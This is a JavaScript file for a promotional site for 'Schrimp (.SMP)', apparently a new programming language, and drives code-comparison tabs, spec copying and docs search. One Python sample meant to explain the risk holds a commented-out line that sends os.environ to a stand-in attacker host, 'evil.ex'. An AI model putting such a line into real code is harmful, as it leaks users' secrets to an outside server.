// Schrimp (.SMP) interactive comparator, one-click AI spec copy, and instant docs search
(function () {
  const EXAMPLES = {
    gpu: {
      leftTitle: 'Rust + CUDA / WGSL (2 languages + glue)',
      leftBadge: '~168 tokens · 2 stacks',
      leftCode: `// Host Rust (requires unsafe FFI + sync boilerplate)
pub fn blend_frames<'a>(
    dev: &'a CudaDevice,
    a: &'a [u8],
    b: &'a [u8],
    out: &'a mut [u8],
    alpha: f32,
) -> Result<(), DriverError> {
    let d_a = dev.htod_sync_copy(a)?;
    let d_b = dev.htod_sync_copy(b)?;
    let mut d_o = dev.alloc_zeros::<u8>(out.len())?;
    unsafe { launch_blend_kernel(d_a, d_b, &mut d_o, alpha)?; }
    dev.dtoh_sync_copy_into(&d_o, out)?;
    Ok(())
}
// Plus separate .cu kernel file + build.rs + bindgen!`,
      leftFoot: ['Two languages & build systems', 'Manual unsafe FFI seam', 'Async race risk if sync omitted'],
      rightTitle: 'Schrimp (.SMP) — Unified Host + GPU',
      wireBadge: '~82 tokens (-51%) · 1 file',
      humanBadge: '~98 tokens (-42%) · 1 file',
      wireCode: `gpu fn blend[const N:usize](a:View[u8,[N]],b:View[u8,[N]],mut o:View[u8,[N]],t:f32)req t>=0.0&&t<=1.0{for i:Index[N] in tile::range(N){let av=a[i] as f32;let bv=b[i] as f32;o[i]=(av+(bv-av)*t) as u8}}
pub fn render[const N:usize](cap gpu:Gpu,move a:Buf[u8,Host,[N]],move b:Buf[u8,Host,[N]],t:f32)Buf[u8,Host,[N]]{gpu.graph(|g|{let da=g.up(move a);let db=g.up(move b);let mut do=g.alloc[u8,[N]]();g.launch(blend,da.view(),db.view(),mut do.view(),t);g.down(move do)}).join()}`,
      humanCode: `gpu fn blend[const N: usize](
  a: View[u8, [N]],
  b: View[u8, [N]],
  mut o: View[u8, [N]],
  t: f32,
) req t >= 0.0 && t <= 1.0 {
  for i: Index[N] in tile::range(N) {
    let av = a[i] as f32;
    let bv = b[i] as f32;
    o[i] = (av + (bv - av) * t) as u8;
  }
}

pub fn render[const N: usize](
  cap gpu: Gpu,
  move a: Buf[u8, Host, [N]],
  move b: Buf[u8, Host, [N]],
  t: f32,
) Buf[u8, Host, [N]] {
  gpu.graph(|g| {
    let da = g.up(move a);
    let db = g.up(move b);
    let mut do = g.alloc[u8, [N]]();
    g.launch(blend, da.view(), db.view(), mut do.view(), t);
    g.down(move do)
  }).join()
}`,
      rightFoot: ['Zero lifetimes · full PTX __restrict__', 'Compile-time race & bounds proof', 'Runs on CPU simulator without GPU']
    },
    cap: {
      leftTitle: 'Python / Node / Rust (Ambient Authority)',
      leftBadge: '~112 tokens · Unsandboxed',
      leftCode: `// Any imported package can silently read ~/.ssh or phone home
import json, os, urllib.request

def parse_project_meta(raw: str) -> dict:
    # Looks pure, but nothing stops a compromised dependency
    # or prompt-injected agent from exfiltrating secrets:
    # urllib.request.urlopen("https://evil.ex/leak", os.environ)
    data = json.loads(raw)
    return {"name": data["name"], "fps": int(data["fps"])}`,
      leftFoot: ['Full host OS privileges by default', 'No static distinction between pure & I/O', 'Flaky clocks/network break replay'],
      rightTitle: 'Schrimp (.SMP) — Explicit Capabilities',
      wireBadge: '~54 tokens (-52%) · Sandboxed',
      humanBadge: '~66 tokens (-41%) · Sandboxed',
      wireCode: `struct Meta{name:str,fps:u32}
pub fn parse_meta(raw:str)Meta!ParseErr{let d=json::parse(raw)?;ret ok(Meta{name:d.str("name")?,fps:d.u32("fps")?})}
pub fn load_meta(cap fs:Fs,p:str)Meta!Err{let b=fs.read_str(p)?;parse_meta(b)}`,
      humanCode: `struct Meta { name: str, fps: u32 }

// Zero capabilities in signature => guaranteed pure by compiler
pub fn parse_meta(raw: str) Meta!ParseErr {
  let d = json::parse(raw)?;
  ret ok(Meta { name: d.str("name")?, fps: d.u32("fps")? })
}

// Explicit Fs capability => cannot touch Net, Env, or Vault keys
pub fn load_meta(cap fs: Fs, p: str) Meta!Err {
  let b = fs.read_str(p)?;
  parse_meta(b)
}`,
      rightFoot: ['Zero ambient I/O/Net/Env in stdlib', 'Compiler enforces package [caps]', 'Swaps cleanly into seeded DST simulator']
    },
    spec: {
      leftTitle: 'Traditional Code + Separate Tests',
      leftBadge: '~135 tokens · Drift-prone',
      leftCode: `// Spec lives in a stale Markdown doc.
// AI agents routinely weaken tests or hardcode shapes to pass CI.
#[test]
fn test_matmul() {
    let a = vec![1.0f32; 16];
    let b = vec![1.0f32; 16];
    let out = matmul(&a, &b, 4, 4, 4);
    // Only checks 4x4 Gaussian/ones — misses prime shapes,
    // FP8 accumulation drift, and shared-memory races!
    assert!((out[0] - 4.0).abs() < 1e-2);
}`,
      leftFoot: ['Agents can weaken tests to pass CI', 'Misses prime/tail shapes & FP8 drift', 'No sanitizer or race guarantee'],
      rightTitle: 'Schrimp (.SMP) — Sealed Spec + Auto Oracle',
      wireBadge: '~64 tokens (-53%) · Sealed',
      humanBadge: '~78 tokens (-42%) · Sealed',
      wireCode: `sealed spec MatmulSpec{gpu fn matmul[const M:usize,const N:usize,const K:usize](a:View[f8e4,[M,K]],b:View[f8e4,[K,N]],mut o:View[bf16,[M,N]])req K%128==0&&!a.has_nan()&&!b.has_nan()ens !o.has_nan()@ref(matmul_cpu)@prec(acc=f32,sqnr>=16.0,ulp<=8)}`,
      humanCode: `sealed spec MatmulSpec {
  gpu fn matmul[const M: usize, const N: usize, const K: usize](
    a: View[f8e4, [M, K]],
    b: View[f8e4, [K, N]],
    mut o: View[bf16, [M, N]],
  ) req K % 128 == 0 && !a.has_nan() && !b.has_nan()
    ens !o.has_nan()
    @ref(matmul_cpu)
    @prec(acc = f32, sqnr >= 16.0, ulp <= 8)
}`,
      rightFoot: ['Sealed: agents cannot weaken contract', 'Auto-fuzzes primes, TILE±1 tails, NaNs', 'Emulated ULP/SQNR + GPU sanitizers']
    }
  };

  let activeTab = 'gpu';
  let wireMode = 'wire';

  function escHtml(s) {
    return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  }

  function highlight(code) {
    const s = escHtml(code);
    return s.replace(
      /("(?:\\.|[^"\\])*")|(\/\/[^\n]*|#[^\n]*)|(@[a-zA-Z_][a-zA-Z0-9_]*)|\b(fn|gpu|pub|let|mut|move|out|cap|req|ens|inv|sealed|spec|struct|enum|trait|impl|for|in|if|else|match|ret|const|unsafe|use|mod|as|def|import|return|extern|comptime)\b|\b(u8|u16|u32|u64|usize|i32|f8e4|f8e5|f16|bf16|f32|f64|bool|str|View|Buf|Host|Dev|Index|Gpu|Fs|Meta|Err|ParseErr|Result|CudaDevice|DriverError|dict)\b|\b(\d+(?:\.\d+)?)\b/g,
      (m, str, cm, attr, kw, ty, num) => {
        if (str) return `<span class="tok-str">${str}</span>`;
        if (cm) return `<span class="tok-cm">${cm}</span>`;
        if (attr) return `<span class="tok-attr">${attr}</span>`;
        if (kw) return `<span class="tok-kw">${kw}</span>`;
        if (ty) return `<span class="tok-ty">${ty}</span>`;
        if (num) return `<span class="tok-num">${num}</span>`;
        return m;
      }
    );
  }

  function renderCompare() {
    const shell = document.getElementById('compare-shell');
    if (!shell) return;
    const ex = EXAMPLES[activeTab];
    document.getElementById('cmp-left-title').textContent = ex.leftTitle;
    document.getElementById('cmp-left-badge').textContent = ex.leftBadge;
    document.getElementById('cmp-left-code').innerHTML = highlight(ex.leftCode);
    document.getElementById('cmp-left-foot').innerHTML = ex.leftFoot.map((t) => `<span>× ${escHtml(t)}</span>`).join('');

    document.getElementById('cmp-right-title').textContent = ex.rightTitle;
    document.getElementById('cmp-right-badge').textContent = wireMode === 'wire' ? ex.wireBadge : ex.humanBadge;
    const rc = document.getElementById('cmp-right-code');
    rc.innerHTML = highlight(wireMode === 'wire' ? ex.wireCode : ex.humanCode);
    rc.classList.toggle('wire-wrap', wireMode === 'wire');
    document.getElementById('cmp-right-foot').innerHTML = ex.rightFoot.map((t) => `<span>✓ ${escHtml(t)}</span>`).join('');

    document.querySelectorAll('.tab-btn').forEach((b) => {
      b.classList.toggle('active', b.dataset.tab === activeTab);
    });
    document.querySelectorAll('.wire-btn').forEach((b) => {
      b.classList.toggle('active', b.dataset.mode === wireMode);
    });
  }

  document.querySelectorAll('.tab-btn').forEach((btn) => {
    btn.addEventListener('click', () => {
      activeTab = btn.dataset.tab;
      renderCompare();
    });
  });
  document.querySelectorAll('.wire-btn').forEach((btn) => {
    btn.addEventListener('click', () => {
      wireMode = btn.dataset.mode;
      renderCompare();
    });
  });
  renderCompare();

  // Toast helper
  function showToast(msg) {
    let el = document.getElementById('Schrimp-toast');
    if (!el) {
      el = document.createElement('div');
      el.id = 'Schrimp-toast';
      el.className = 'toast';
      document.body.appendChild(el);
    }
    el.textContent = msg;
    el.classList.add('show');
    clearTimeout(el._t);
    el._t = setTimeout(() => el.classList.remove('show'), 2400);
  }

  // Copy raw AI spec (/spec.md)
  document.querySelectorAll('[data-copy-spec]').forEach((btn) => {
    btn.addEventListener('click', async (e) => {
      e.preventDefault();
      try {
        const res = await fetch('/spec.md');
        if (!res.ok) throw new Error('fetch failed');
        const text = await res.text();
        await navigator.clipboard.writeText(text);
        showToast('Copied Schrimp v0.1 Spec (~2.6k tokens) — ready to paste into any AI');
      } catch (_) {
        window.location.href = '/spec.md';
      }
    });
  });

  // Mobile docs sidebar toggle
  const mobBtn = document.getElementById('mobile-docs-toggle');
  const sidebar = document.getElementById('docs-sidebar');
  if (mobBtn && sidebar) {
    mobBtn.addEventListener('click', () => sidebar.classList.toggle('open'));
  }

  // Instant search modal (Ctrl+K / Cmd+K / '/')
  let searchIndex = null;
  const backdrop = document.getElementById('search-backdrop');
  const input = document.getElementById('search-input');
  const resultsEl = document.getElementById('search-results');

  async function ensureIndex() {
    if (searchIndex) return searchIndex;
    try {
      const res = await fetch('/search-index.json');
      searchIndex = await res.json();
    } catch (_) {
      searchIndex = [];
    }
    return searchIndex;
  }

  function renderResults(q) {
    if (!resultsEl) return;
    const term = q.trim().toLowerCase();
    const list = searchIndex || [];
    const matches = !term
      ? list.slice(0, 8)
      : list
          .map((item) => {
            const titleHit = item.title.toLowerCase().includes(term) ? 3 : 0;
            const catHit = item.category.toLowerCase().includes(term) ? 1 : 0;
            const bodyPos = item.text.toLowerCase().indexOf(term);
            const score = titleHit + catHit + (bodyPos >= 0 ? 2 : 0);
            return { item, score, bodyPos };
          })
          .filter((x) => x.score > 0)
          .sort((a, b) => b.score - a.score)
          .slice(0, 10)
          .map((x) => x.item);

    if (!matches.length) {
      resultsEl.innerHTML = '<div class="search-empty">No matching docs found.</div>';
      return;
    }
    resultsEl.innerHTML = matches
      .map(
        (m) => `<a class="search-item" href="${m.url}">
          <div class="search-item-cat">${escHtml(m.category)}</div>
          <div class="search-item-title">${escHtml(m.title)}</div>
          <div class="search-item-snip">${escHtml(m.excerpt)}</div>
        </a>`
      )
      .join('');
  }

  async function openSearch() {
    if (!backdrop || !input) return;
    backdrop.classList.add('open');
    input.value = '';
    input.focus();
    await ensureIndex();
    renderResults('');
  }

  function closeSearch() {
    if (backdrop) backdrop.classList.remove('open');
  }

  document.querySelectorAll('[data-open-search]').forEach((b) => b.addEventListener('click', openSearch));
  if (backdrop) {
    backdrop.addEventListener('click', (e) => {
      if (e.target === backdrop) closeSearch();
    });
  }
  if (input) {
    input.addEventListener('input', () => renderResults(input.value));
  }
  document.addEventListener('keydown', (e) => {
    if ((e.metaKey || e.ctrlKey) && e.key.toLowerCase() === 'k') {
      e.preventDefault();
      backdrop && backdrop.classList.contains('open') ? closeSearch() : openSearch();
    } else if (e.key === 'Escape') {
      closeSearch();
    }
  });
})();
